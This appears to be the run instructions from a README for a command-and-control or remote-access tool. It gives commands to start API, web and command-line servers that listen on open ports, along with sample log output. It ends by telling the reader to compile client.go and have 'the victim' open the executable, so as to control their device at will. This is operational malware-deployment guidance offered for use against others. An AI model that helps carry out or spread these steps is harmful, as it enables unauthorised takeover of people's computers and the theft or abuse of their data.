# Run
After configuring the environment, first run `server_api.py` in `code/zh`:
```bash
cd code/zh
python server_api.py
```
Example output:
```
[12/20/25 10:00:00] INFO     2025-12-20 10:00:00,865 - INFO - Copyright: Copyright © Zhao Bokai, All Rights Reserved.                                                   server_api.py:322
                    INFO     2025-12-20 10:00:00,871 - INFO - Program starting                                                                                          server_api.py:302
                    INFO     2025-12-20 10:00:00,874 - INFO - Initializing server                                                                                       server_api.py:273
                    INFO     2025-12-20 10:00:00,876 - INFO - Certificate path: ../cert.pem, Key path: ../key.pem                                                       server_api.py:274
                    INFO     2025-12-20 10:00:00,882 - INFO - SSL certificate loaded successfully                                                                       server_api.py:279
                    INFO     2025-12-20 10:00:00,884 - INFO - Starting server: 0.0.0.0:8765                                                                             server_api.py:287
                    INFO     2025-12-20 10:00:00,908 - INFO - server listening on 0.0.0.0:8765                                                                              server.py:341
                    INFO     2025-12-20 10:00:00,911 - INFO - Server started successfully                                                                               server_api.py:290
[2025-12-20 10:00:00 -0500] [1467724] [INFO] Running on http://0.0.0.0:5000 (CTRL + C to quit)
                    INFO     2025-12-20 10:00:00,914 - INFO - Running on http://0.0.0.0:5000 (CTRL + C to quit)    
```

Then, if you want the web interface, run `server_web.py`:
```bash
python server_web.py
```
Example output:
```
2025-12-20 09:33:13,526 - INFO - Copyright: Copyright © Zhao Bokai, All Rights Reserved.
2025-12-20 09:33:13,527 - INFO - Starting program...
[2025-12-20 09:33:13 -0500] [1450846] [INFO] Running on http://0.0.0.0:8000 (CTRL + C to quit)
2025-12-20 09:33:13,529 - INFO - Running on http://0.0.0.0:8000 (CTRL + C to quit)
```
Access this URL and enter the password.

Or, if you want command-line mode:
```bash
python server.py
```
Example output:
```
[09:36:16] [*] Copyright: Copyright © Zhao Bokai, All Rights Reserved.                                                                    server.py:26
[09:36:16] [*] Program starting                                                                                                           server.py:26
[09:36:16] [*] Verifying password                                                                                                         server.py:26
[09:36:16] [+] Verification successful, cookie: {'Cookie': 'e6f452c657764158a01af9db65eb2f80eb295bebe6e67fa2667a8c0d355f5c1b'}            server.py:38
(server)>
```

Finally, go back to the previous directory and compile `client.go`:
```bash
cd ..
go build -o <output_filename> client.go
```
Have the victim open the compiled executable file. If the configuration is correct and permissions allow, you will be able to control their device at will.

Let's get started!